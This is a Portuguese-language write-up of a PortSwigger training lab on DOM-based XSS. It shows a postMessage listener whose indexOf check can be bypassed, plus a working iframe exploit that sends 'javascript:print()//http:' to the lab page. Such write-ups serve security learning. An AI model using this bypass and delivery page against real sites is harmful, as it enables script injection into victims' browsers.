# Lab 02 — DOM XSS via Web Messages e JavaScript URL

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/dom-based/controlling-the-web-message-source/lab-dom-xss-using-web-messages-and-a-javascript-url
**Categoria:** DOM-based

## Objetivo

Bypassar verificação fraca de `indexOf` para injetar `javascript:` URL via postMessage.

## Vulnerabilidade

A página tem um listener que verifica se a mensagem contém `"http:"` ou `"https:"` usando `indexOf()`, depois atribui a mensagem a `location.href`:

```javascript
// Código vulnerável
window.addEventListener('message', function(e) {
  var url = e.data;
  if (url.indexOf('http:') > -1 || url.indexOf('https:') > -1) {
    location.href = url;
  }
});
```

**Bypass:** A verificação usa `indexOf` para encontrar a string em **qualquer posição**. O payload `javascript:print()//http:` contém `http:` (no comentário) e passa a validação, mas o navegador executa o protocolo `javascript:`.

## Passos para resolver

1. Localizar o listener com verificação de `indexOf` no código da página (DevTools → Sources)
2. Identificar que o resultado é atribuído a `location.href`
3. Construir payload que satisfaz `indexOf('http:')` mas executa JavaScript
4. Hospedar e entregar à vítima

## Exploit / Payload

```html
<html>
  <body>
    <!--
      Payload: javascript:print()//http:
      - "javascript:" → protocolo executado pelo location.href
      - "print()" → função executada
      - "//http:" → comentário JavaScript que satisfaz a verificação indexOf
    -->
    <iframe
      src="https://SEU-LAB-ID.web-security-academy.net/"
      onload="this.contentWindow.postMessage('javascript:print()//http:', '*')">
    </iframe>
  </body>
</html>
```

## Por que funciona

A verificação com `indexOf` procura a substring `http:` em qualquer posição da string — não verifica se é um protocolo URL legítimo no início. O payload `javascript:print()//http:` satisfaz a condição (a string `http:` está presente ao final), mas quando atribuído a `location.href`, o navegador interpreta o protocolo `javascript:` e executa `print()`. O `//http:` é tratado como um comentário de linha única em JavaScript, sendo ignorado na execução. A validação é contornada porque verifica presença de substring, não o protocolo real da URL.
